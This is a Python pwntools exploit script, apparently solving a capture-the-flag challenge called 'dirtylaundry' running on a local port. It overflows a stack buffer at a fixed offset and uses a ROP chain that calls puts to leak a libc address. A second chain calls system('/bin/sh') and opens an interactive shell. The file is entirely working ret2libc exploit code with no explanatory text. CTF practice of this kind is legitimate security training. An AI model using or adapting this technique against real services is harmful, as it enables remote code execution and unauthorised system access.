from pwn import *

elf = ELF("./dirtylaundry/chal")
libc = ELF("./libc.so.6")
context.binary = elf
context.log_level = "info"

OFFSET = 72
pop_rdi_r14 = 0x4011a7  # pop rdi; pop r14; ret
ret = 0x40101a

p = remote("127.0.0.1", 1337)

leak_payload = b"A" * OFFSET
leak_payload += p64(pop_rdi_r14)
leak_payload += p64(elf.got["puts"])  # rdi
leak_payload += p64(0)                # r14
leak_payload += p64(elf.plt["puts"])
leak_payload += p64(ret)
leak_payload += p64(elf.symbols["main"])

p.sendlineafter(b"Add your laundry: ", leak_payload)
p.recvuntil(b"Laundry complete")

puts_leak = u64(p.recvn(6).ljust(8, b"\x00"))
log.success(f"puts leak: {hex(puts_leak)}")

libc.address = puts_leak - libc.symbols["puts"]
log.success(f"libc base: {hex(libc.address)}")

p.recvuntil(b"Add your laundry: ")

shell_payload = b"A" * OFFSET
shell_payload += p64(pop_rdi_r14)
shell_payload += p64(next(libc.search(b"/bin/sh\x00")))  # rdi
shell_payload += p64(0)                                  # r14
shell_payload += p64(libc.symbols["system"])

p.sendline(shell_payload)
p.interactive()